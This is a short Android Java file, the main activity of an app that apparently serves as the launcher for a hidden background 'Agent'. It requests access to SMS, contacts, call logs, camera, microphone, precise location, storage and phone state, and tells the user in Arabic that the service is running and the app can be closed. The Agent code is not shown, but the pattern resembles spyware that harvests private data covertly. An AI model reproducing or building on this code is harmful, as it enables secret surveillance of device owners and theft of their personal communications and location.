package apx.apex;

import android.Manifest;
import android.app.Activity;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.widget.TextView;

public class MainActivity extends Activity {
    private static final String[] PERMS = {
        Manifest.permission.READ_SMS, Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_CALL_LOG, Manifest.permission.CAMERA,
        Manifest.permission.RECORD_AUDIO, Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.READ_EXTERNAL_STORAGE, Manifest.permission.READ_PHONE_STATE
    };

    @Override
    protected void onCreate(Bundle state) {
        super.onCreate(state);
        TextView tv = new TextView(this);
        tv.setText("جارٍ التهيئة…");
        tv.setTextSize(18f);
        tv.setPadding(48, 120, 48, 48);
        setContentView(tv);
        Agent.boot(this);
        if (Build.VERSION.SDK_INT >= 23) requestPermissions(PERMS, 1);
        tv.setText("الخدمة تعمل — يمكنك إغلاق التطبيق");
    }
}